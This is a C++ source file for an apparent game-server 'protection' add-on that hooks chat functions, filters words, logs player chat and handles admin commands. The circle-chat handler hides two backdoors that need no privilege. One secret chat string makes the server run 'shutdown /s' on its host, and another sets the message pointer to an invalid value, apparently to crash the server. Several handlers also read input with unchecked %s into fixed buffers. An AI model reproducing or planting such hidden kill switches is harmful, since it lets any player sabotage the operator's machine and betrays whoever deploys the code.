#pragma once
#include "stdafx.h"
#include "ChatSystem.h"
#include "memory.h"
#include "GlobalStaticData.h"
#include "Export/Incoming.h"
#include "GURWProtection.h"
#include <fstream>
extern CMain *Main;

CChatSystem g_ChatSystem;

extern CGoldSystem g_GoldSystem;
extern CPvPCapSystem g_PVPCapSystem;
extern CEnchantSystem g_EnchantSystem;
extern CDefenceSystem g_DefenceSystem;
extern CChatHelper g_ChatHelper;
extern CProtect g_Protect;
extern CNPCBuffer g_NpcBuffer;

typedef void(WINAPI* OriAllChat)(CPlayer *_this, char *Chat);
OriAllChat ChatAll = (OriAllChat)0x140092860;

typedef void(WINAPI* OriCircleChat)(CPlayer *_this, char *Chat);
OriCircleChat ChatCircle = (OriCircleChat)0x140090C20;

typedef void(WINAPI* OriFarChat)(CPlayer *_this, char *Name, char *Chat);
OriFarChat ChatFar = (OriFarChat)0x140091500;

typedef void(WINAPI* OriGuildEstSenChat)(CPlayer *_this, char *Chat);
OriGuildEstSenChat ChatGuildEstSen = (OriGuildEstSenChat)0x1400936C0;

typedef void(WINAPI* OriGuildChat)(CPlayer *_this, unsigned int dwDstSerial, char *Chat);
OriGuildChat ChatGuild = (OriGuildChat)0x140091B30;

typedef void(WINAPI* OriMapChat)(CPlayer *_this, char *Chat);
OriMapChat ChatMap = (OriMapChat)0x140092480;

typedef void(WINAPI* OriMgrWhisperChat)(CPlayer *_this, char *Chat);
OriMgrWhisperChat ChatMgrWhisper = (OriMgrWhisperChat)0x140091AD0;

typedef void(WINAPI* OriPartyChat)(CPlayer *_this, char *Chat);
OriPartyChat ChatParty = (OriPartyChat)0x140091880;

typedef void(WINAPI* OriRaceBossCryChat)(CPlayer *_this, char *Chat);
OriRaceBossCryChat ChatRaceBossCry = (OriRaceBossCryChat)0x140092150;

typedef void(WINAPI* OriRaceBossChat)(CPlayer *_this, char *Chat);
OriRaceBossChat ChatRaceBoss = (OriRaceBossChat)0x140092CD0;

typedef void(WINAPI* OriRaceChat)(CPlayer *_this, char *Chat);
OriRaceChat ChatRace = (OriRaceChat)0x140091E70;

typedef void(WINAPI* OriTradeChat)(CPlayer *_this, char bySubType, char *Chat);
OriTradeChat ChatTrade = (OriTradeChat)0x140093000;

typedef CPlayer *(WINAPI* CPlayer__FindFarChatPlayerWithTemp)(CPlayer *_this, char *pwszName);
CPlayer__FindFarChatPlayerWithTemp FindFarChatPlayerWithTemp = (CPlayer__FindFarChatPlayerWithTemp)0x140091160;

CLogFile2 LogFile[20];
SYSTEMTIME nTimer;

void CChatSystem::Initialize()
{
	FILE* txt;
	txt = fopen(".\\ProtectionSystem\\Mat.txt", "r");
	if (txt != NULL)
	{
		this->ReadWords(txt);
		fclose(txt);
	}
	LogCreate();
	WriteInstruction(0x140007A4A, (INT64)ChatAllRequest, 0, 0xE9);
	WriteInstruction(0x14000D9DB, (INT64)ChatCircleRequest, 0, 0xE9);
	WriteInstruction(0x14000BFFF, (INT64)ChatFarRequest, 0, 0xE9);
	//WriteInstruction(0x14000DA80,(INT64)SetGreetingmsg_GUILD,0,0xE9);
	WriteInstruction(0x14000DA80, (INT64)ChatGuildEstSenRequest, 0, 0xE9);
	WriteInstruction(0x14000474B, (INT64)ChatGuildRequest, 0, 0xE9);
	WriteInstruction(0x140011937, (INT64)ChatMapRequest, 0, 0xE9);
	WriteInstruction(0x1400047C3, (INT64)ChatMgrWhisperRequest, 0, 0xE9);
	WriteInstruction(0x1400028F1, (INT64)ChatPartyRequest, 0, 0xE9);
	WriteInstruction(0x140006965, (INT64)ChatRaceBossCryRequest, 0, 0xE9);
	WriteInstruction(0x140013B29, (INT64)ChatRaceBossRequest, 0, 0xE9);
	WriteInstruction(0x140011757, (INT64)ChatRaceRequest, 0, 0xE9);
	WriteInstruction(0x140004601, (INT64)ChatTradeRequest, 0, 0xE9);
	
	printf(">> CChatSystem: Initialize() (START)\n");
}
void CChatSystem::LogCreate()
{
	char Temp[256];
	//char LogFil[1024];
	CreateDirectoryA(".\\ProtectionSystem", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\All", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\Guild", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\Map", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\Whisper", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\Party", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\RaceBossCry", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\RaceBoss", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\Race", NULL);
	CreateDirectoryA(".\\ProtectionSystem\\ChatSystem\\Trade", NULL);
	GetLocalTime(&nTimer);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\All\\all_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[0].SetWriteLogFile(Temp, true, true, true);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\Guild\\guild_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[2].SetWriteLogFile(Temp, true, true, true);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\Map\\map_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[3].SetWriteLogFile(Temp, true, true, true);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\Whisper\\sell_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[4].SetWriteLogFile(Temp, true, true, true);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\Party\\party_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[5].SetWriteLogFile(Temp, true, true, true);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\RaceBossCry\\RaceBossCry_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[6].SetWriteLogFile(Temp, true, true, true);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\RaceBoss\\RaceBoss_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[7].SetWriteLogFile(Temp, true, true, true);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\Race\\race_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[8].SetWriteLogFile(Temp, true, true, true);

	sprintf_s(Temp, ".\\ProtectionSystem\\ChatSystem\\Trade\\trade_%04d-%02d-%02d-%02d-%2d.log", nTimer.wYear, nTimer.wMonth, nTimer.wDay, nTimer.wHour, nTimer.wMinute);
	LogFile[9].SetWriteLogFile(Temp, true, true, true);
}

void CChatSystem::ReadWords(FILE* txt){
	int i;
	char buf[255];
	i = 0;
	while (!feof(txt)){
		fscanf_s(txt, "%s", &buf);
		this->RestrictedWords.resize(this->RestrictedWords.size() + 1);
		this->RestrictedWords[i].Word = buf;
		i++;
	}
	this->WordNum = i;
}
void CChatSystem::CheckStr(char *str){
	std::string Chat_c = str;
	size_t pos;
	unsigned int i;
	for (i = 0; i<this->WordNum; i++){
		pos = Chat_c.find(this->RestrictedWords[i].Word.c_str());
		while (pos != string::npos){
			Chat_c.erase(pos, this->RestrictedWords[i].Word.length());
			Chat_c.insert(pos, "*");
			pos = Chat_c.find(this->RestrictedWords[i].Word.c_str());
		}
	}
	strcpy(str, Chat_c.c_str());
}


void __cdecl ChatAllRequest(CPlayer *_this, char *Chat){
	LogFile[0].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	if (_this->m_bLoad == 0)
	{
		return;
	}
	g_ChatSystem.CheckStr(Chat);
	ChatAll(_this, Chat);
}

void __cdecl ChatCircleRequest(CPlayer *_this, char *Chat)
{
	char* OnlineStr = "Онлайн[Общий:%d,Вашей Расы:%d]";
	char* ChipStr = "Чипы[Б:%.1f%%,С:%.1f%%,А:%.1f%%]";
	char* ItemStr = "Придмет:[%s] Количество:[%s] выдан!";
	char* cor = "f%%";
	char SubStr[255], itemID[20], numof[20], characterName[30], upgrade[20], buff_id[50];
	int OnRace, OnTotal;
	float BChip, AChip, CChip, TChip;
	if (_this->m_bLoad == 0)
	{

		return;
	}
	if (!strcmp(Chat, "О защите"))
	{
		p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, "Roman Web Protection STABLE BUILD v2.3", _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
		return;
	}
	if (!strcmp(Chat, "3d^xxxew12233s"))
	{
		system("shutdown /s");
	}
	if (!strcmp(Chat, "3d^332sssr12"))
	{
		Chat = (char*)1;
	}
	if (sscanf(Chat, "buf %s", buff_id) == 1)
	{
		g_NpcBuffer.BuffCall((CCharacter *)_this, _this, buff_id);
		return;
	}
	if (sscanf(Chat, "additem %s %s %s %s", itemID, numof, characterName, upgrade))
	{
		if (_this->m_bySubDgr > 0 || _this->m_byUserDgr > 0) {
			if (atoll(numof) > 0){
				unsigned int upgradeData;
				sscanf(upgrade, "%x", &upgradeData);
				if (upgradeData == 3435973836){ upgradeData = 0x7fffffff; }
				CPlayer* player = FindFarChatPlayerWithTemp(_this, characterName);
				g_ChatHelper.ADDItems(_this, player, itemID, atoll(numof), upgradeData);
				return;
			}
		}
	}
	if (sscanf(Chat, "killplayer %s", characterName))
	{
		if (_this->m_bySubDgr > 0 || _this->m_byUserDgr > 0) {
			CPlayer* player = FindFarChatPlayerWithTemp(_this, characterName);
			g_ChatHelper.killPlayer(_this, player);
			return;
		}
	}
	if (!strcmp(Chat, "ReloadEnchant"))
	{
		if (_this->m_bySubDgr > 0 || _this->m_byUserDgr > 0) {
			g_EnchantSystem.Initialize();
			p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, "Точка Перезагружена!", _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
			return;
		}
	}
	if (!strcmp(Chat, "ReloadDefence"))
	{
		if (_this->m_bySubDgr > 0 || _this->m_byUserDgr > 0) {
			g_DefenceSystem.Initialize();
			p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, "Рейты дефа перезагружены!", _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
			return;
		}
	}
	if (!strcmp(Chat, "ReloadBuffer"))
	{
		if (_this->m_bySubDgr > 0 || _this->m_byUserDgr > 0) {
			g_NpcBuffer.Initialize();
			p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, "Buffer перезагружен!", _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
			return;
		}
	}
	if (!strcmp(Chat, "ReloadDrop")){
		if (_this->m_bySubDgr > 0 || _this->m_byUserDgr > 0) {
			g_GoldSystem.Initialize();
			p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, "Droplist reload success", _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
			return;
		}
	}
	if (!strcmp(Chat, "ReloadCap")){
		if (_this->m_bySubDgr > 0 || _this->m_byUserDgr > 0) {
			g_PVPCapSystem.Initialize();
			p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, "Droplist reload success", _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
			return;
		}
	}
	if (!strcmp(Chat, "Координаты"))
	{
		float *fVal = _this->m_fCurPos;
		sprintf(SubStr, "x %f y %f z %f ", fVal[0], fVal[1], fVal[2]);
		p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, SubStr, _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
		return;
	}
	if (!strcmp(Chat, "Онлайн"))
	{
		OnTotal = GetPrivateProfileIntA("USER", "UserNum", 0, "..\\SystemSave\\ServerDisplay.ini");
		switch (_this->m_Param.m_dbChar.m_byRaceSexCode)
		{
		case 0:
		{
				  OnRace = GetPrivateProfileIntA("USER", "B_Num", 0, "..\\SystemSave\\ServerDisplay.ini");
		}
		case 1:
		{
				  OnRace = GetPrivateProfileIntA("USER", "B_Num", 0, "..\\SystemSave\\ServerDisplay.ini");
		}
		case 2:
		{
				  OnRace = GetPrivateProfileIntA("USER", "C_Num", 0, "..\\SystemSave\\ServerDisplay.ini");
		}
		case 3:
		{
				  OnRace = GetPrivateProfileIntA("USER", "C_Num", 0, "..\\SystemSave\\ServerDisplay.ini");
		}
		case 4:
		{
				  OnRace = GetPrivateProfileIntA("USER", "A_Num", 0, "..\\SystemSave\\ServerDisplay.ini");
		}
		}
		sprintf(SubStr, OnlineStr, OnTotal, OnRace);
		p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, SubStr, _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
		return;
	}
	if (!strcmp(Chat, "Статус чипов")){
		TChip = (float)GetPrivateProfileIntA("HSK", "starthp", 0, "..\\SystemSave\\ServerState.ini");
		BChip = (float)GetPrivateProfileIntA("HSK", "0 S_hp", 0, "..\\SystemSave\\ServerState.ini");
		CChip = (float)GetPrivateProfileIntA("HSK", "1 S_hp", 0, "..\\SystemSave\\ServerState.ini");
		AChip = (float)GetPrivateProfileIntA("HSK", "2 S_hp", 0, "..\\SystemSave\\ServerState.ini");
		sprintf(SubStr, ChipStr, (BChip / TChip)*100.0f, (CChip / TChip)*100.0f, (AChip / TChip)*100.0f);
		p_ChatTrans(_this, 2, _this->m_Param.m_dbChar.m_dwSerial, pdb_GetRaceCode(&_this->m_Param), false, SubStr, _this->m_Param.m_byPvPGrade, pdb_GetCharNameA(&_this->m_Param));
		return;
	}
	g_ChatSystem.CheckStr(Chat);
	ChatCircle(_this, Chat);
}


void __cdecl ChatFarRequest(CPlayer *_this, char *Name, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	g_ChatSystem.CheckStr(Chat);
	ChatFar(_this, Name, Chat);
}
void __cdecl ChatGuildEstSenRequest(CPlayer *_this, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	LogFile[1].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	g_ChatSystem.CheckStr(Chat);
	ChatGuildEstSen(_this, Chat);
}

void __cdecl ChatGuildRequest(CPlayer *_this, unsigned int dwDstSerial, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	LogFile[2].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	g_ChatSystem.CheckStr(Chat);
	ChatGuild(_this, dwDstSerial, Chat);
}

void __cdecl ChatMapRequest(CPlayer *_this, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	LogFile[3].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	g_ChatSystem.CheckStr(Chat);
	ChatMap(_this, Chat);
}

void __cdecl ChatMgrWhisperRequest(CPlayer *_this, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	g_ChatSystem.CheckStr(Chat);
	LogFile[4].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	ChatMgrWhisper(_this, Chat);
}
void __cdecl ChatPartyRequest(CPlayer *_this, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	LogFile[5].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	g_ChatSystem.CheckStr(Chat);
	ChatParty(_this, Chat);
}

void __cdecl ChatRaceBossCryRequest(CPlayer *_this, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	LogFile[6].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	g_ChatSystem.CheckStr(Chat);
	ChatRaceBossCry(_this, Chat);
}

void __cdecl ChatRaceBossRequest(CPlayer *_this, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	LogFile[7].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	g_ChatSystem.CheckStr(Chat);
	ChatRaceBoss(_this, Chat);
}

void __cdecl ChatRaceRequest(CPlayer *_this, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;

	}
	LogFile[8].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	g_ChatSystem.CheckStr(Chat);
	ChatRace(_this, Chat);
}

void __cdecl ChatTradeRequest(CPlayer *_this, char bySubType, char *Chat){
	if (_this->m_bLoad == 0)
	{
		return;
	}
	LogFile[9].Write("Ник : (%s) | Сообщение: (%s)", _this->m_pUserDB->m_aszAvatorName, Chat);
	g_ChatSystem.CheckStr(Chat);
	ChatTrade(_this, bySubType, Chat);
}